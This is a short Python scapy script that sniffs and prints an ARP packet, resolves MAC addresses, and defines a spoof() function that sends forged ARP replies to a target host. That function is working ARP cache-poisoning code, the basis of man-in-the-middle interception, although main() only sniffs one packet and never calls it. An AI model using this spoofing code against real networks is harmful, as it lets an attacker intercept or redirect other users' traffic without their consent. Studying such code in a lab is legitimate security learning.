from scapy.all import *
from scapy.layers.l2 import ARP, Ether

def listen_arp_request() -> PacketList:
    pkt = sniff(filter="arp", count = 1)
    return pkt

def inspect_arp_packet(pkt: Packet):
    pkt[ARP].show()

def transmit_arp_packet(pkt: Packet):
    sendp(pkt)

def create_arp_request(target_ip: str):
    pkt = ARP(op=1, pdst=target_ip)
    return pkt

def get_mac(target_ip: str):
    arp_request = create_arp_request(target_ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")

    # combines the two protocol layers
    pkt = broadcast / arp_request

    # sends the packet and waits for a response
    answered_list = srp(pkt, timeout=1, verbose=False)[0]

    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        return None

def spoof(target_ip: str, spoofed_ip: str):

    target_mac = get_mac(target_ip)

    if target_mac is None:
        print(f"Could not find the MAC address for {target_ip}")
        return

    # Creates a spoofed ARP reply 
    arp_reply = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoofed_ip)

    # combines the ARP reply with an Ethernet frame and transmits it
    sendp(Ether(dst=target_mac) / arp_reply, verbose=False)

def main():
    
    print()

    getting_traffic = True
    mac_address = "00:11:22:33:44:55"

    while getting_traffic:

        pkts = listen_arp_request()

        if not pkts:
            continue

        pkt = pkts[0]

        inspect_arp_packet(pkt)

        getting_traffic = False

if __name__ == "__main__":
    main()